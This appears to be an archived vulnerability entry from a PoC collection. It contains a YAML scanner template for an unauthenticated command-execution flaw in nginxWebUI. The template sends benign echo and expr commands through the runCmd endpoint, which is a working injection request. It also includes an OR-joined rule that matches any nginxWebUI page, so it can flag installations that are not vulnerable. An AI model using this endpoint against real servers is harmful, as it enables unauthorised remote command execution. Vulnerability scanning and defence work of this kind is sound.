---
title: 'nginxwebui-rce: Nginx Web UI RCE'
cve: ''
severity: 高危
type: ''
vendor: f5
product: Nginx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nginxwebui-rce.yaml
biupoc_url: https://poc.biu.life/ti/JJ1hpKYXdZsUotvQT3DMKXOBrK4t3gu17ndRneeS30Mtxe1zHnb_UlazQ65mptnpItPs8lo
references:
- https://medium.com/@tvvzvpb186/0day-vulnerability-found-in-nginxwebui-remote-code-execution-rce-exploit-04ded20f090f
- https://github.com/komomon/nginxWebUI_runCmd_RCE
- https://s4e.io/tools/nginx-webui-remote-code-execution
- https://s4e.io/tools/nginxwebui-runcmd-remote-code-execution-scanner
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/nginxwebui-runcmd-remote-command-execution-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2024-3736
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/nginxwebui-runcmd-rce.yaml
- https://github.com/cym1102/nginxWebUI/files/14818455/nginxwebui.rce.3.9.9.pdf
---

# nginxwebui-rce: Nginx Web UI RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JJ1hpKYXdZsUotvQT3DMKXOBrK4t3gu17ndRneeS30Mtxe1zHnb_UlazQ65mptnpItPs8lo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nginx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="nginxWebUI"

## PoC

```yaml
id: nginxwebui-rce

info:
  name: Nginx Web UI RCE
  author: xpoc
  severity: high
  verified: true
  description: |-
    fofa: app="nginxWebUI"
  tags: nginx,rce
  created: 2023/06/28

set:
  s1: randomInt(100000000, 200000000)
  s2: randomInt(10000, 20000)
  s3: string("nginx_") + randomLowercase(5)
rules:
  r0:
    request:
      method: GET
      path: /AdminPage/conf/runCmd?cmd=expr%20{{s1}}%20-%20{{s2}}%26%26echo%20nginx
    expression: response.status == 200 && response.body.bcontains(bytes(string(s1 - s2))) && response.body.bcontains(b"运行失败") && response.content_type.contains("application/json")
  r1:
    request:
      method: GET
      path: /AdminPage/conf/runCmd?cmd=echo%20{{s3}}
    expression: response.status == 200 && response.body.bcontains(bytes(s3)) && response.body.contains(b"运行成功") && response.content_type.contains("application/json")
  r2:
    request:
      method: GET
      path: /aDminPage/about
    expression: response.status == 200 && response.body.ibcontains(b"<title>nginxWebUI</title>") && response.content_type.contains("text/html")
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_nginxwebui-rce-nginx-web-ui-rce.yaml`](../../pocs/2025/2025_nginxwebui-rce-nginx-web-ui-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nginxwebui-rce.yaml
- https://medium.com/@tvvzvpb186/0day-vulnerability-found-in-nginxwebui-remote-code-execution-rce-exploit-04ded20f090f
- https://github.com/komomon/nginxWebUI_runCmd_RCE
- https://s4e.io/tools/nginx-webui-remote-code-execution
- https://s4e.io/tools/nginxwebui-runcmd-remote-code-execution-scanner
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/nginxwebui-runcmd-remote-command-execution-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2024-3736
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/nginxwebui-runcmd-rce.yaml
- https://github.com/cym1102/nginxWebUI/files/14818455/nginxwebui.rce.3.9.9.pdf
